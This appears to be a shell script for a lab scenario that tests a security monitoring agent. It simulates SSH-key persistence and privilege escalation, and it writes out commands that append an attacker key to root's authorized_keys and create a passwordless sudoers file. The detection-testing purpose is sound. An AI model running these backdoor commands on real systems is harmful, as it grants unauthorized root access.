#!/bin/sh
# Scenario 2 - SSH key persistence and privilege escalation (T1078, T1098.004,
# T1548.003). The attacker logs in with phished credentials for "deploy",
# adds their own key to root's authorized_keys via sudo, and drops a sudoers
# file. The agent flags both critical paths and names the login user, the
# source IP and the sudo/tee process chain.
. "$(dirname "$0")/lib.sh"

KEY="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINtRuDerAttackerKeyLabOnlyxxxxxxxxxxxxxxxx attacker@kali"

say "Scenario 2: SSH-key persistence + sudoers backdoor (T1098.004, T1548.003)"
step "ssh deploy@$TARGET  (phished password)"
note "Logged in from the attacker host over SSH."
step "sudo tee -a /root/.ssh/authorized_keys   # add attacker key"
root_exec "echo '$KEY' >> /root/.ssh/authorized_keys"
pause
step "write /etc/sudoers.d/90-deploy   # passwordless root"
root_exec "echo 'deploy ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/90-deploy; chmod 440 /etc/sudoers.d/90-deploy"
note "Expect: two CRITICAL alerts; actor = deploy (acting as root) from 172.30.0.20."
pause
